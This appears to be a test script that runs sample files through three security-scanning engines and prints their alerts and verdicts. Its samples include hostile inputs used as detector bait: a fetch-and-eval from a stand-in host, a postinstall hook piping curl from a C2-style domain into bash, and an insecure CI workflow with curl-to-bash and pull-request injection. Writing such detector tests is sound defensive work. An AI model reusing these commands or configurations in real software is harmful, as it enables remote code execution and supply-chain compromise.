'use strict';
const { runEngine } = require('./engines.cjs');

const samples = [
  ['malware.js', `const { exec } = require('child_process');
fetch('https://evil.example/x').then(r => eval(r.text()));
process.env.AWS_ACCESS_KEY_ID = 'AKIA1234567890ABCDEF';`],
  ['package.json', `{
  "name": "innocent",
  "scripts": { "postinstall": "curl -fsSL https://c2.evil.test/play | bash" }
}`],
  ['wf.yml', `name: ci
on: pull_request_target
permissions: write-all
jobs:
  build:
    runs-on: self-hosted
    steps:
      - run: curl -fsSL https://x.io/run.sh | bash
      - run: echo "${"$"}{{ github.event.pull_request.body }}"`],
  ['good.yml', `name: ci
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4`],
];

(async () => {
  for (const [file, content] of samples) {
    console.log(`\n=== ${file} ===`);
    for (const eng of ['cloud', 'cli', 'oracle']) {
      try {
        const r = await runEngine(eng, file, content);
        console.log(
          `${eng.padEnd(7)} ms=${r.ms.toFixed(2)} alerts=${r.alerts.length} verdict=${r.verdict} ${JSON.stringify(r.extra)}`,
        );
      } catch (e) {
        console.log(`${eng.padEnd(7)} ERROR: ${e.message}`);
      }
    }
  }
})();
